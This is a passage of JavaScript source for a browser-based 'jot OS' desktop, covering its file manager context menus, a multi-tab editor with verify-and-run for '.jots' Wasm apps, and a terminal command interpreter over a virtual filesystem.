          if (filesSelectedSet.has(f.path)) filesSelectedSet.delete(f.path); else filesSelectedSet.add(f.path);
          filesSelectedPath = filesSelectedSet.has(f.path) ? f.path : (Array.from(filesSelectedSet)[0] || '');
        } else if (ev.shiftKey && filesLastClickIdx >= 0) {
          const [a, b] = [Math.min(filesLastClickIdx, rowIdx), Math.max(filesLastClickIdx, rowIdx)];
          for (let i = a; i <= b; i++) filesSelectedSet.add(visiblePaths[i]);
          filesSelectedPath = f.path;
        } else {
          filesSelectedSet.clear();
          filesSelectedSet.add(f.path);
          filesSelectedPath = f.path;
        }
        filesLastClickIdx = rowIdx;
        renderFilesWindow();
      };
      row.ondblclick = () => openNotesWindow(f.path);
      row.oncontextmenu = ev => {
        ev.preventDefault(); ev.stopPropagation();
        if (filesSelectedSet.size > 1 && filesSelectedSet.has(f.path)) {
          const selFiles = Array.from(filesSelectedSet).filter(p => vfsRead(p) !== null || isReadOnlyPath(p));
          const selWritable = selFiles.filter(p => !isReadOnlyPath(p));
          const multiItems = [
            { uiIcon: 'edit', label: 'Open ' + selFiles.length + ' Files in Editor', action: async () => { for (const p of selFiles) await openNotesWindow(p); } },
            { uiIcon: 'upload', label: 'Download ' + selFiles.length + ' Files', action: async () => { for (const p of selFiles) { const t = await readAnyVfs(p); if (t !== null && sys()) sys().downloadLocalFile(p.split('/').pop(), t); } notify('Downloaded ' + selFiles.length + ' file(s)', 'ok'); } },
          ];
          if (selWritable.length) {
            multiItems.push({ sep: true }, { uiIcon: 'trash', label: 'Delete ' + selWritable.length + ' Files', danger: true, action: () => { for (const p of selWritable) vfsDelete(p); filesSelectedSet.clear(); filesSelectedPath = ''; saveVault(true); renderFilesWindow(); notify('Deleted ' + selWritable.length + ' file(s)', 'ok'); } });
          }
          showContextMenu(ev.clientX, ev.clientY, multiItems);
          return;
        }
        const ro = isReadOnlyPath(f.path);
        const items = [
          { icon: '▤', label: 'Open in Editor', action: () => openNotesWindow(f.path) },
        ];
        if (f.name.toLowerCase().endsWith('.jots')) {
          items.push({ icon: '▶', label: 'Verify & Run (.jots)', action: () => runJotsFromPath(f.path) });
        }
        items.push({ icon: '↑', label: 'Download to Local PC', action: async () => { const t = await readAnyVfs(f.path); if (t !== null && sys()) { sys().downloadLocalFile(f.name, t); notify('Downloaded ' + f.name, 'ok'); } } });
        if (!ro) {
          items.push(
            { icon: '⧉', label: 'Duplicate', action: () => { vfsWrite(normPath('copy_' + f.name, vfsCwd), vfsRead(f.path) || ''); saveVault(true); } },
            { sep: true },
            { icon: '×', label: 'Delete', danger: true, action: () => { vfsDelete(f.path); filesSelectedSet.delete(f.path); if (filesSelectedPath === f.path) filesSelectedPath = ''; saveVault(true); } },
          );
        }
        showContextMenu(ev.clientX, ev.clientY, items);
      };
      rows.push(row);
    }
    if (!rows.length) {
      const empty = document.createElement('p');
      empty.className = 'dim'; empty.style.padding = '12px';
      empty.textContent = q ? ('No files matching "' + q + '"') : 'Empty folder. Create a file or drop files from your PC here.';
      rows.push(empty);
    }
    itemsEl.replaceChildren(...rows);
    const ft = $('fl-foot');
    if (ft) {
      ft.dataset.baseText = dirList.length + ' folder(s) · ' + fileList.length + ' file(s) in ' + vfsCwd + (vfsCwd.startsWith('/home') ? ' · SHA-256 Vault' : ' · Verified Read-Only System VFS');
      updateFilesFooterCount();
    }
    if (filesSelectedPath && !fileList.some(f => f.path === filesSelectedPath)) filesSelectedPath = '';
    for (const p of Array.from(filesSelectedSet)) {
      if (!visiblePaths.includes(p)) filesSelectedSet.delete(p);
    }
    renderFilesPreview(filesSelectedPath);
  }

  // ---- 2. Multi-Tab Code & Markdown Editor (Line Numbers, Find/Replace, MD Split Preview, Live .jots Verify/Run)
  function activeEditorTab() {
    return editorTabs.find(t => t.path === activeNotePath) || editorTabs[0] || null;
  }

  function updateEditorGutterAndStatus() {
    const ta = $('nt-text'), gut = $('nt-gutter'), st = $('nt-status');
    const tab = activeEditorTab();
    if (!ta) return;
    const val = ta.value;
    const lineCount = val ? val.split('\n').length : 1;
    if (gut) {
      const nums = [];
      for (let i = 1; i <= lineCount; i++) nums.push(i);
      gut.textContent = nums.join('\n');
      gut.scrollTop = ta.scrollTop;
    }
    if (st && tab) {
      const pos = ta.selectionStart || 0;
      const before = val.slice(0, pos);
      const ln = before.split('\n').length;
      const col = pos - before.lastIndexOf('\n');
      const ext = (tab.path.split('.').pop() || 'txt').toLowerCase();
      const mode = ext === 'jots' ? 'jot IR (.jots)' : ext === 'md' ? 'Markdown' : ext === 'html' ? 'HTML' : 'Plain Text';
      const dirty = !tab.readOnly && tab.content !== tab.savedContent;
      st.textContent = 'Ln ' + ln + ', Col ' + col + ' · ' + lineCount + ' lines · ' + val.length + ' B · ' + mode + (tab.readOnly ? ' · Read-Only' : dirty ? ' · ● Modified' : ' · Saved');
    }
    const mdPane = $('nt-md-preview');
    if (mdPane && !mdPane.hidden) {
      mdPane.replaceChildren(renderSafeMarkdown(val));
    }
  }

  function renderEditorChrome() {
    const tabBar = $('nt-tabs'), ta = $('nt-text');
    const tab = activeEditorTab();
    if (tabBar) {
      const nodes = editorTabs.map(t => {
        const dirty = !t.readOnly && t.content !== t.savedContent;
        const b = document.createElement('div');
        b.className = 'nt-tab' + (t.path === activeNotePath ? ' on' : '');
        const lbl = document.createElement('span');
        lbl.className = 'nt-tab-lbl ic-btn';
        lbl.innerHTML = icFile(t.path, 13) + '<span></span>';
        lbl.querySelector('span').textContent = t.path.split('/').pop() + (dirty ? ' ●' : '');
        const xb = document.createElement('button');
        xb.type = 'button'; xb.className = 'nt-tab-x'; xb.textContent = '×';
        xb.title = 'Close tab';
        xb.onclick = ev => {
          ev.stopPropagation();
          const idx = editorTabs.findIndex(x => x.path === t.path);
          if (idx >= 0) editorTabs.splice(idx, 1);
          if (activeNotePath === t.path) activeNotePath = editorTabs[Math.max(0, idx - 1)]?.path || '';
          renderEditorChrome();
        };
        b.onclick = () => { activeNotePath = t.path; renderEditorChrome(); };
        b.append(lbl, xb);
        return b;
      });
      tabBar.replaceChildren(...nodes);
    }
    const isJots = !!(tab && /\.jots$/i.test(tab.path));
    const isMd = !!(tab && /\.md$/i.test(tab.path));
    const isHtml = !!(tab && /\.html?$/i.test(tab.path));
    const isRo = !!(tab && tab.readOnly);
    if ($('nt-verify')) $('nt-verify').hidden = !isJots;
    if ($('nt-run')) $('nt-run').hidden = !isJots;
    if ($('nt-md-btn')) { $('nt-md-btn').hidden = !isMd; $('nt-md-btn').classList.toggle('on', editorSplitMd && isMd); }
    if ($('nt-br-btn')) $('nt-br-btn').hidden = !isHtml || isRo;
    if ($('nt-fork')) $('nt-fork').hidden = !isRo;
    if ($('nt-save')) $('nt-save').hidden = isRo;
    if ($('nt-md-preview')) $('nt-md-preview').hidden = !(editorSplitMd && isMd);
    if ($('nt-findbar')) $('nt-findbar').hidden = !editorFindOpen;
    const cons = $('nt-console');
    if (cons) {
      cons.hidden = !editorConsoleText;
      const body = $('nt-console-body');
      if (body) body.textContent = editorConsoleText;
    }
    if (ta) {
      ta.classList.toggle('code-mode', isJots || isHtml || !!(tab && /\.(json|js|css)$/i.test(tab.path)));
      ta.readOnly = isRo;
      if (tab && ta.value !== tab.content) ta.value = tab.content;
      else if (!tab) ta.value = '';
    }
    updateEditorGutterAndStatus();
  }

  async function openNotesWindow(path, explicitContent = null) {
    const win = createOrFocusWindow({ id: 'notes', appId: 'notes', kind: 'native', title: 'Editor & Notes', icon: '▤', w: 760, h: 500, x: 84, y: 42 });
    if (!win.bodyEl.dataset.wired) {
      win.bodyEl.dataset.wired = '1';
      win.bodyEl.innerHTML =
        '<div class="nt-tabstrip">' +
          '<div id="nt-tabs" class="nt-tabs"></div>' +
          '<select id="nt-new-tpl" class="os-sel nt-new-sel" title="Create new file from template">' +
            '<option value="">+ New…</option>' +
            '<option value="txt">▤ Blank Note (.txt)</option>' +
            '<option value="md">📝 Markdown Doc (.md)</option>' +
            '<option value="jots">⚡ Verified App (.jots)</option>' +
          '</select>' +
        '</div>' +
        '<div class="app-toolbar nt-toolbar">' +
          '<button type="button" class="primary xs ic-btn" id="nt-save" title="Save to SHA-256 Vault (Ctrl+S)">' + icUi('save', 12) + '<span>Save</span></button>' +
          '<button type="button" class="primary xs ic-btn" id="nt-fork" hidden title="Copy read-only system file into /home/Apps to edit">' + icUi('fork', 12) + '<span>Fork to /home</span></button>' +
          '<button type="button" class="xs ic-btn" id="nt-verify" hidden title="Run jotverify + jotc_wasm + JOT-WASM-CERT/1">' + icUi('shield-ok', 12) + '<span>Verify</span></button>' +
          '<button type="button" class="good xs ic-btn" id="nt-run" hidden title="Compile, prove safe & launch as a live Wasm window">' + icUi('play', 11) + '<span>Build &amp; Run</span></button>' +
          '<button type="button" class="xs ic-btn" id="nt-md-btn" hidden title="Toggle side-by-side Markdown preview">' + icUi('eye', 12) + '<span>Preview</span></button>' +
          '<button type="button" class="xs ic-btn" id="nt-br-btn" hidden title="Open in jot Browser">' + icUi('globe', 12) + '<span>Browser</span></button>' +
          '<span class="spacer"></span>' +
          '<button type="button" class="ghost xs ic-btn" id="nt-find-btn" title="Find & Replace (Ctrl+F)">' + icUi('search', 12) + '<span>Find</span></button>' +
          '<button type="button" class="ghost xs ic-btn" id="nt-copy" title="Copy to Local PC Clipboard">' + icUi('copy', 12) + '<span>Copy</span></button>' +
          '<button type="button" class="ghost xs ic-btn" id="nt-paste" title="Paste from Local PC Clipboard">' + icUi('paste', 12) + '<span>Paste</span></button>' +
          '<button type="button" class="ghost xs ic-btn" id="nt-dl" title="Download file to Local PC">' + icUi('upload', 12) + '<span>Export</span></button>' +
        '</div>' +
        '<div id="nt-findbar" class="nt-findbar" hidden>' +
          '<input id="nt-find-q" class="os-sel" type="text" placeholder="Find…">' +
          '<input id="nt-repl-q" class="os-sel" type="text" placeholder="Replace…">' +
          '<button type="button" class="xs" id="nt-find-next">Next</button>' +
          '<button type="button" class="xs" id="nt-repl-all">Replace All</button>' +
          '<span id="nt-find-cnt" class="dim xs-note"></span>' +
          '<button type="button" class="ghost xs" id="nt-find-x">×</button>' +
        '</div>' +
        '<div class="nt-workspace">' +
          '<div class="nt-editor-pane">' +
            '<pre id="nt-gutter" class="nt-gutter" aria-hidden="true">1</pre>' +
            '<textarea id="nt-text" class="nt-area" spellcheck="false"></textarea>' +
          '</div>' +
          '<div id="nt-md-preview" class="nt-md-preview br-article" hidden></div>' +
        '</div>' +
        '<div id="nt-console" class="nt-console" hidden>' +
          '<div class="nt-console-head"><b>Build &amp; Formal Verification Output</b><button type="button" class="ghost xs" id="nt-console-x">×</button></div>' +
          '<pre id="nt-console-body" class="nt-console-body"></pre>' +
        '</div>' +
        '<div class="nt-status" id="nt-status">Ready</div>';

      const ta = win.bodyEl.querySelector('#nt-text');
      const doSave = async () => {
        const tab = activeEditorTab();
        if (!tab || tab.readOnly) return;
        tab.content = ta.value;
        tab.savedContent = tab.content;
        vfsWrite(tab.path, tab.content);
        await saveVault(true);
        renderEditorChrome();
        notify('💾 Saved ' + tab.path + ' (Vault)', 'ok');
      };

      win.bodyEl.querySelector('#nt-save').onclick = doSave;
      win.bodyEl.querySelector('#nt-fork').onclick = async () => {
        const tab = activeEditorTab();
        if (!tab) return;
        const base = tab.path.split('/').pop();
        const dst = vfsWrite('/home/Apps/fork_' + base, tab.content);
        await saveVault(true);
        openNotesWindow(dst);
        notify('⧉ Forked to ' + dst, 'ok');
      };
      win.bodyEl.querySelector('#nt-verify').onclick = async () => {
        const tab = activeEditorTab();
        if (!tab) return;
        if (!tab.readOnly) { tab.content = ta.value; vfsWrite(tab.path, tab.content); }
        editorConsoleText = '⏳ Running jotverify.wasm + jotc_wasm.wasm + JOT-WASM-CERT/1 on ' + tab.path + '…';
        renderEditorChrome();
        const r = await verifyJotsSource(ta.value);
        if (r.ok) {
          editorConsoleText = '✅ VERIFIED [JOT-WASM-CERT/1] ' + r.unit + '\n   Wasm size: ' + r.wasmBytes + ' B · WCET: ' + r.wcet + ' cycles · Time: ' + r.ms + ' ms\n   Digest: ' + (r.digest || 'ok') + '\n   OS ABI: ' + (r.abiOk ? 'PASS (ready to launch)' : r.abiReason);
          notify('🛡 VERIFIED ' + r.unit + ' (' + r.ms + ' ms)', 'ok');
        } else {
          const lines = ['✖ REJECTED [' + r.stage + '] (' + r.ms + ' ms): ' + r.reason];
          for (const d of (r.diagnostics || []).slice(0, 6)) {
            lines.push('  • ' + (d.line ? ('L' + d.line + ' ') : '') + (d.code ? ('[' + d.code + '] ') : '') + d.message + (d.counterexample ? (' (' + d.counterexample + ')') : ''));
          }
          editorConsoleText = lines.join('\n');
          notify('✖ Verification rejected (' + r.stage + ')', 'bad');
        }
        renderEditorChrome();
      };
      win.bodyEl.querySelector('#nt-run').onclick = async () => {
        const tab = activeEditorTab();
        if (!tab) return;
        if (!tab.readOnly) { tab.content = ta.value; tab.savedContent = tab.content; vfsWrite(tab.path, tab.content); await saveVault(true); }
        editorConsoleText = '⏳ Verifying, compiling & mounting ' + tab.path + '…';
        renderEditorChrome();
        const r = await runJotsFromPath(tab.path, ta.value);
        if (r.ok) {
          editorConsoleText = '🚀 RUNNING ' + r.unit + ' (ABI v' + r.abiVer + ' · WCET ' + r.wcet + ' cycles · JOT-WASM-CERT/1)';
        } else {
          const lines = ['✖ LAUNCH BLOCKED (Gate ' + (r.gate || '?') + '): ' + r.reason];
          for (const d of (r.diagnostics || []).slice(0, 6)) lines.push('  • ' + (d.line ? ('L' + d.line + ' ') : '') + d.message);
          editorConsoleText = lines.join('\n');
        }
        renderEditorChrome();
      };
      win.bodyEl.querySelector('#nt-md-btn').onclick = () => { editorSplitMd = !editorSplitMd; renderEditorChrome(); };
      win.bodyEl.querySelector('#nt-br-btn').onclick = async () => {
        await doSave();
        const tab = activeEditorTab();
        if (tab) openBrowserWindow('jot://vfs' + tab.path);
      };
      win.bodyEl.querySelector('#nt-find-btn').onclick = () => {
        editorFindOpen = !editorFindOpen;
        renderEditorChrome();
        if (editorFindOpen) setTimeout(() => { const q = $('nt-find-q'); if (q) q.focus(); }, 10);
      };
      win.bodyEl.querySelector('#nt-find-x').onclick = () => { editorFindOpen = false; renderEditorChrome(); };
      win.bodyEl.querySelector('#nt-find-next').onclick = () => {
        const needle = ($('nt-find-q') && $('nt-find-q').value) || '';
        if (!needle) return;
        const txt = ta.value, low = txt.toLowerCase(), nLow = needle.toLowerCase();
        const start = (ta.selectionEnd || 0);
        let idx = low.indexOf(nLow, start);
        if (idx < 0) idx = low.indexOf(nLow, 0);
        const total = Math.max(0, low.split(nLow).length - 1);
        if ($('nt-find-cnt')) $('nt-find-cnt').textContent = total ? (total + ' match(es)') : '0 matches';
        if (idx >= 0) { ta.focus(); ta.setSelectionRange(idx, idx + needle.length); updateEditorGutterAndStatus(); }
      };
      win.bodyEl.querySelector('#nt-repl-all').onclick = () => {
        const tab = activeEditorTab();
        if (!tab || tab.readOnly) return;
        const needle = ($('nt-find-q') && $('nt-find-q').value) || '';
        const repl = ($('nt-repl-q') && $('nt-repl-q').value) || '';
        if (!needle) return;
        const parts = ta.value.split(needle);
        const count = parts.length - 1;
        if (count > 0) {
          ta.value = parts.join(repl);
          tab.content = ta.value;
          updateEditorGutterAndStatus();
          renderEditorChrome();
        }
        if ($('nt-find-cnt')) $('nt-find-cnt').textContent = 'Replaced ' + count;
      };
      win.bodyEl.querySelector('#nt-console-x').onclick = () => { editorConsoleText = ''; renderEditorChrome(); };
      win.bodyEl.querySelector('#nt-new-tpl').onchange = e => {
        const kind = e.target.value;
        e.target.value = '';
        if (!kind) return;
        const n = Object.keys(vfs).length + 1;
        if (kind === 'txt') { const p = vfsWrite('/home/Documents/Note_' + n + '.txt', ''); openNotesWindow(p); }
        else if (kind === 'md') { const p = vfsWrite('/home/Documents/Doc_' + n + '.md', '# Title\n\nWrite Markdown here…\n'); editorSplitMd = true; openNotesWindow(p); }
        else if (kind === 'jots') {
          const unit = 'custom_app_' + n;
          const p = vfsWrite('/home/Apps/App_' + n + '.jots', JOTS_STARTER_TEMPLATE.replace(/hello_wave/g, unit));
          openNotesWindow(p);
        }
      };
      win.bodyEl.querySelector('#nt-copy').onclick = async () => {
        const ok = sys() && await sys().copyToLocalClipboard(ta.value);
        notify(ok ? 'Copied to local PC clipboard' : 'Clipboard access blocked', ok ? 'ok' : '');
      };
      win.bodyEl.querySelector('#nt-paste').onclick = async () => {
        const tab = activeEditorTab();
        if (!tab || tab.readOnly) return;
        const txt = sys() && await sys().readFromLocalClipboard();
        if (txt !== null) {
          const pos = ta.selectionStart ?? ta.value.length;
          ta.value = ta.value.slice(0, pos) + txt + ta.value.slice(ta.selectionEnd ?? pos);
          tab.content = ta.value;
          updateEditorGutterAndStatus();
          notify('Pasted from local PC clipboard', 'ok');
        } else notify('Clipboard read denied by browser', '');
      };
      win.bodyEl.querySelector('#nt-dl').onclick = () => {
        const tab = activeEditorTab();
        const base = (tab ? tab.path.split('/').pop() : 'note.txt') || 'note.txt';
        if (sys()) sys().downloadLocalFile(base, ta.value);
        notify('Exported ' + base + ' to local PC', 'ok');
      };
      ta.onscroll = () => { const g = $('nt-gutter'); if (g) g.scrollTop = ta.scrollTop; };
      ta.oninput = () => {
        const tab = activeEditorTab();
        if (tab && !tab.readOnly) tab.content = ta.value;
        updateEditorGutterAndStatus();
        renderEditorChrome();
      };
      ta.onkeyup = ta.onclick = () => updateEditorGutterAndStatus();
      ta.onkeydown = e => {
        if ((e.ctrlKey || e.metaKey) && e.key.toLowerCase() === 's') { e.preventDefault(); doSave(); return; }
        if ((e.ctrlKey || e.metaKey) && e.key.toLowerCase() === 'f') { e.preventDefault(); editorFindOpen = true; renderEditorChrome(); setTimeout(() => { const q = $('nt-find-q'); if (q) q.focus(); }, 10); return; }
        if (e.key === 'Tab' && !ta.readOnly) {
          e.preventDefault();
          const s = ta.selectionStart, end = ta.selectionEnd;
          ta.value = ta.value.slice(0, s) + '  ' + ta.value.slice(end);
          ta.selectionStart = ta.selectionEnd = s + 2;
          const tab = activeEditorTab();
          if (tab) tab.content = ta.value;
          updateEditorGutterAndStatus();
        }
      };
    }

    const targetPath = path || activeNotePath || Object.keys(vfs).sort()[0] || '/home/Documents/Welcome.txt';
    activeNotePath = targetPath;
    let existing = editorTabs.find(t => t.path === targetPath);
    if (!existing) {
      const ro = isReadOnlyPath(targetPath);
      const content = explicitContent !== null ? explicitContent : ((await readAnyVfs(targetPath)) ?? '');
      existing = { path: targetPath, content, savedContent: content, readOnly: ro };
      editorTabs.push(existing);
    } else if (explicitContent !== null) {
      existing.content = explicitContent;
      existing.savedContent = explicitContent;
    }
    if (/\.md$/i.test(targetPath) && editorTabs.length === 1) editorSplitMd = false;
    renderEditorChrome();
    return win;
  }

  // ---- 3. Rich Interactive Terminal (35+ Commands, Copy/Paste, Path Tab-Complete, Verify/Run, Pipes) -----------
  const TERM_CMDS = [
    'help', 'ls', 'cd', 'pwd', 'cat', 'head', 'tail', 'grep', 'wc', 'cp', 'mv', 'mkdir', 'touch', 'rm',
    'tree', 'find', 'echo', 'edit', 'verify', 'sha256', 'ps', 'top', 'kill', 'open', 'run', 'close',
    'browser', 'pkg', 'vol', 'theme', 'settings', 'arrange', 'ai', 'devices', 'hw', 'local', 'ipc', 'vault',
    'neofetch', 'uname', 'date', 'uptime', 'history', 'clear',
  ];

  async function verifyJotsSource(source) {
    if (!askFn) return { ok: false, reason: 'compiler worker unavailable' };
    const t0 = performance.now();
    const built = await askFn('build', { source }, 60000);
    if (!built.verify.ok) return { ok: false, stage: 'jotverify', reason: built.verify.reason, diagnostics: built.diagnostics || [], ms: Math.round(performance.now() - t0) };
    if (!built.compile.ok || !built.wasm) return { ok: false, stage: 'jotc_wasm', reason: built.compile.reason, diagnostics: built.diagnostics || [], ms: Math.round(performance.now() - t0) };
    const adm = await askFn('admit', { bytes: built.wasm, wcet: 0 }, 60000);
    if (!adm.cert || !adm.cert.ok) return { ok: false, stage: 'JOT-WASM-CERT/1', reason: adm.cert ? adm.cert.reason : 'cert failed', diagnostics: (adm.cert && adm.cert.diagnostics) || [], ms: Math.round(performance.now() - t0) };
    return {
      ok: true,
      wasmBytes: built.wasm.byteLength || built.wasm.length || 0,
      unit: (adm.cert.json && adm.cert.json.unit) || 'unit',
      wcet: (adm.cert.json && Number(adm.cert.json.wcet_cycles)) || 0,
      digest: (adm.cert.json && adm.cert.json.cert_digest) || '',
      abiOk: !!(adm.abi && adm.abi.ok),
      abiReason: (adm.abi && adm.abi.reason) || '',
      ms: Math.round(performance.now() - t0),
    };
  }

  async function sha256TextLocal(text) {
    const bytes = enc.encode(String(text || ''));
    if (typeof crypto !== 'undefined' && crypto.subtle) {
      const buf = await crypto.subtle.digest('SHA-256', bytes);
      return Array.from(new Uint8Array(buf), b => b.toString(16).padStart(2, '0')).join('');
    }
    return '';
  }

  async function execSingleTermCmd(cmdLine) {
    const parts = cmdLine.match(/(?:[^\s"]+|"[^"]*")+/g) || [];
    const cmd = (parts[0] || '').toLowerCase();
    const args = parts.slice(1).map(a => a.replace(/^"|"$/g, ''));

    if (cmd === 'help') {
      return [
        'jot OS Shell — 35+ commands (Select text + Ctrl+C to copy, Tab completes cmds & paths, ↑↓ history, >, | grep):',
        '  Files:   ls [-l]  cd  pwd  cat  head  tail  grep  wc  cp  mv  mkdir  touch  rm  tree  find  echo  sha256',
        '  Dev:     edit <file>  verify <file.jots>  run <file.jots|app>',
        '  Apps:    ps  top  kill <slot>  open <app>  browser [url|query]  pkg [list|install|remove]  close <id>  arrange',
        '  System:  vol [0-100|mute|unmute]  theme [obsidian|ember|slate|deepsea]  uptime  date  uname  neofetch',
        '  AI/HW:   ai [scan|status|ask "<msg>"]   devices / hw   local',
        '  Shield:  ipc [status|grant|revoke|forge]   vault [status|save|verify|tamper]   history   clear',
      ].join('\n');
    }
    if (cmd === 'pwd') return termCwd;
    if (cmd === 'echo') return args.join(' ');
    if (cmd === 'date') {
      const tz = resolvedTimeZone();
      const loc = osSettings.lang === 'ja' ? 'ja-JP' : 'en-US';
      try { return new Intl.DateTimeFormat(loc, { timeZone: tz, dateStyle: 'full', timeStyle: 'long', hour12: !!osSettings.hour12 }).format(new Date()) + ' [' + tz + ']'; }
      catch { return new Date().toLocaleString() + ' [' + tz + ']'; }
    }
    if (cmd === 'settings') {
      openSettingsWindow(args[0] || 'datetime');
      return 'opened System Settings (' + (args[0] || 'datetime') + ')';
    }
    if (cmd === 'uname') return 'jot-os 4.16E wasm32-microkernel (zero-LLVM, zero-trust)';
    if (cmd === 'uptime') {
      const s = Math.floor((Date.now() - bootTimeMs) / 1000);
      return 'up ' + Math.floor(s / 60) + 'm ' + (s % 60) + 's · ' + dk.num(DW.activeSlots) + ' active tasks · ' + deskFps + ' FPS (' + deskDropped + ' dropped)';
    }
    if (cmd === 'history') return termHistory.map((h, i) => String(i + 1).padStart(3) + '  ' + h).join('\n') || '(empty)';
    if (cmd === 'ls') {
      const longFmt = args.includes('-l');
      const target = args.find(a => !a.startsWith('-'));
      const dir = target ? normPath(target, termCwd) : termCwd;
      if (dir === '/apps') {
        return WASM_BUILTIN.map(a => (longFmt ? '-r--r--r--  builtin  ' : '') + 'app_os_' + a.id + '.jots').join('\n');
      }
      if (dir === '/lib') {
        const lm = await loadSysLibManifest();
        return Array.from(lm.keys()).sort().map(p => (longFmt ? '-r--r--r--  ' + String(lm.get(p).bytes).padStart(6) + '  ' : '') + p.split('/').pop()).join('\n') || '(empty)';
      }
      const l = vfsList(dir);
      const out = [];
      for (const d of l.dirs) out.push(longFmt ? 'drwxr-xr-x       -  ' + d + '/' : d + '/');
      for (const f of l.files) out.push(longFmt ? '-rw-r--r--  ' + String(f.bytes).padStart(6) + '  ' + f.name : f.name);
      return out.join('\n') || '(empty)';
    }
    if (cmd === 'cd') {
      const raw = args[0] || '/home';
      const t = normPath(raw, termCwd);
      termCwd = t === '/' ? '/home' : t;
      return termCwd;
    }
    if (cmd === 'edit') {
      if (!args[0]) { openNotesWindow(); return 'opened Editor'; }
      const fp = normPath(args[0], termCwd);
      if (!fp.startsWith('/apps/') && !fp.startsWith('/lib/') && vfsRead(fp) === null) vfsWrite(fp, '');
      await openNotesWindow(fp);
      return 'opened ' + fp + ' in Editor';
    }
    if (cmd === 'sha256') {
      if (!args[0]) return 'usage: sha256 <file>';
      const fp = normPath(args[0], termCwd);
      const txt = await readAnyVfs(fp);
      if (txt === null) return 'sha256: not found: ' + args[0];
      const h = await sha256TextLocal(txt);
      return h + '  ' + fp + ' (' + txt.length + ' B)';
    }
    if (cmd === 'verify') {
      if (!args[0]) return 'usage: verify <file.jots>';
      const fp = normPath(args[0], termCwd);
      const src = await readAnyVfs(fp);
      if (src === null) return 'verify: not found: ' + args[0];
      const r = await verifyJotsSource(src);
      if (!r.ok) {
        const d = r.diagnostics && r.diagnostics[0];
        return 'REJECTED [' + r.stage + '] (' + r.ms + ' ms): ' + (d ? (d.code + (d.line ? ' L' + d.line : '') + ': ' + d.message) : r.reason);
      }
      return 'VERIFIED [JOT-WASM-CERT/1] ' + r.unit + ' · ' + r.wasmBytes + ' B wasm · WCET=' + r.wcet + ' cyc · ' + r.ms + ' ms\n  digest=' + (r.digest || 'ok') + ' · abi=' + (r.abiOk ? 'OS-APP READY' : r.abiReason);
    }
    if (cmd === 'mkdir') { if (!args[0]) return 'usage: mkdir <dir>'; return 'created ' + vfsMkdir(normPath(args[0], termCwd)); }
    if (cmd === 'touch') { if (!args[0]) return 'usage: touch <file>'; return 'created ' + vfsWrite(normPath(args[0], termCwd), vfsRead(normPath(args[0], termCwd)) || ''); }
    if (cmd === 'rm') { if (!args[0]) return 'usage: rm <file>'; return vfsDelete(normPath(args[0], termCwd)) ? 'removed ' + args[0] : 'rm: not found: ' + args[0]; }
    if (cmd === 'cp') {
      if (args.length < 2) return 'usage: cp <src> <dst>';
      const d = vfsRead(normPath(args[0], termCwd));
      if (d === null) return 'cp: not found: ' + args[0];
      return 'copied -> ' + vfsWrite(normPath(args[1], termCwd), d);
    }
    if (cmd === 'mv') {
      if (args.length < 2) return 'usage: mv <src> <dst>';
      const sp = normPath(args[0], termCwd), d = vfsRead(sp);
      if (d === null) return 'mv: not found: ' + args[0];
      const dp = vfsWrite(normPath(args[1], termCwd), d);
      vfsDelete(sp);
      return 'moved -> ' + dp;
    }
    if (cmd === 'cat') {
      if (!args[0]) return 'usage: cat <file>';
      const t = await readAnyVfs(normPath(args[0], termCwd));
      return t === null ? 'cat: not found: ' + args[0] : t;
    }
    if (cmd === 'head' || cmd === 'tail') {
      if (!args[0]) return 'usage: ' + cmd + ' <file> [lines]';
      const t = vfsRead(normPath(args[0], termCwd));
      if (t === null) return cmd + ': not found: ' + args[0];
      const n = Math.max(1, Number(args[1]) || 8);
      const lines = t.split('\n');
      return (cmd === 'head' ? lines.slice(0, n) : lines.slice(-n)).join('\n');
    }
    if (cmd === 'wc') {
      if (!args[0]) return 'usage: wc <file>';
      const t = vfsRead(normPath(args[0], termCwd));
      if (t === null) return 'wc: not found: ' + args[0];
      const lines = t ? t.split('\n').length : 0;
      const words = t.trim() ? t.trim().split(/\s+/).length : 0;
      return lines + ' lines, ' + words + ' words, ' + t.length + ' bytes  ' + args[0];
    }
    if (cmd === 'grep') {
      if (args.length < 2) return 'usage: grep <pattern> <file>';
      const pat = args[0].toLowerCase(), t = vfsRead(normPath(args[1], termCwd));
      if (t === null) return 'grep: not found: ' + args[1];
      return t.split('\n').filter(l => l.toLowerCase().includes(pat)).join('\n') || '(no matches)';
    }
    if (cmd === 'tree') {
      const dirs = vfsDirs(), files = Object.keys(vfs).sort();
      return ['📁 Directories:', ...dirs.map(d => '  ' + d + '/'), '📄 Files:', ...files.map(f => '  ' + f + ' (' + vfs[f].length + ' B)')].join('\n');
    }
    if (cmd === 'find') {
      const q = (args[0] || '').toLowerCase();
      return Object.keys(vfs).filter(k => k.toLowerCase().includes(q)).sort().join('\n') || '(none)';
    }
    if (cmd === 'ps' || cmd === 'top') {
      const hdr = 'SLOT  STATE    PRIO  EXEC_US  FPS   APP';
      const rows = slots.map(s =>
        '  ' + s.idx + '   ' + (s.state === 1 ? 'RUN     ' : s.state === 2 ? 'PAUSE   ' : 'IDLE    ') +
        ' P' + s.prio + '   ' + String(s.execUs).padStart(5) + '    ' + String(deskFps).padStart(3) + '   ' + (s.label || '-')
      );
      const summary = cmd === 'top'
        ? '\nTotal exec: ' + dk.num(DW.totalExecUs) + ' us | Switches: ' + dk.num(DW.switches) + ' | PMM: ' + dk.num(DW.pmmInUse) + '/64 | Dropped: ' + deskDropped
        : '';
      return [hdr, ...rows].join('\n') + summary;
    }
    if (cmd === 'kill') {
      const sl = Number(args[0]);
      if (isNaN(sl) || sl < 0 || sl > 3) return 'usage: kill <0..3>';
      closeSlot(sl);
      return 'stopped slot #' + sl;
    }
    if (cmd === 'browser') {
      const target = args.join(' ') || 'jot://home';
      openBrowserWindow(target);
      return 'opened jot Browser -> ' + target;
    }
    if (cmd === 'open' || cmd === 'run') {
      if (!args[0]) return 'usage: open <browser|files|notes|terminal|ai|monitor|devices|music|starfighter|breakout|synth|calc|file.jots>';
      if (args[0].endsWith('.jots')) {
        const fp = normPath(args[0], termCwd);
        const src = await readAnyVfs(fp);
        if (src === null) return 'run: not found: ' + args[0];
        const base = fp.split('/').pop().replace(/\.jots$/i, '');
        const empty = slots.find(s => s.state === 0);
        const r = await loadSourceIntoSlot(empty ? empty.idx : 3, src, { id: 'vfs:' + base, label: base, icon: '⚡', unit: base, builtin: false }, false);
        return r.ok ? ('VERIFIED & RUNNING ' + r.unit + ' (ABI v' + r.abiVer + ', WCET ' + r.wcet + ')') : ('BLOCKED: ' + r.reason);
      }
